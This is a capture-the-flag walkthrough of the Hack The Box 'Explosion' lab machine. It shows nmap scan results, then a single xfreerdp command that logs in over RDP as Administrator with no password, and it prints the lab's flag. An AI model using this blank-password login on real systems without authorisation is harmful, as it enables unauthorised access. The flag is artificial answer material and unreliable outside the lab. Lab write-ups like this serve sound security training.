# Explosion Windows Very Easy HTB Machine Writeup

Target: 10.129.144.37
## NMAP Emuneration
```
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-01T12:21:28+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=Explosion
| Issuer: commonName=Explosion
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-11-30T12:16:55
| Not valid after:  2027-06-01T12:16:55
| MD5:   cea1:8c28:4fb1:6b7c:860f:dde9:3b45:8a44
|_SHA-1: dbb6:c05e:d59c:a2fc:dc6a:952c:82a3:3fc3:8317:75dd
| rdp-ntlm-info: 
|   Target_Name: EXPLOSION
|   NetBIOS_Domain_Name: EXPLOSION
|   NetBIOS_Computer_Name: EXPLOSION
|   DNS_Domain_Name: Explosion
|   DNS_Computer_Name: Explosion
|   Product_Version: 10.0.17763
|_  System_Time: 2026-12-01T12:21:20+00:00
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-12-01T12:21:24
|_  start_date: N/A
```
## Get the flag
Old connections that allow non-password login as `Administrator` through `RDP` to control the machine by GUI:
```bash
xfreerdp /v:10.129.144.37 /u:Administrator /dynamic-resolution
```
Flag: `951fa96d7830c451b536be5a6be008a0`
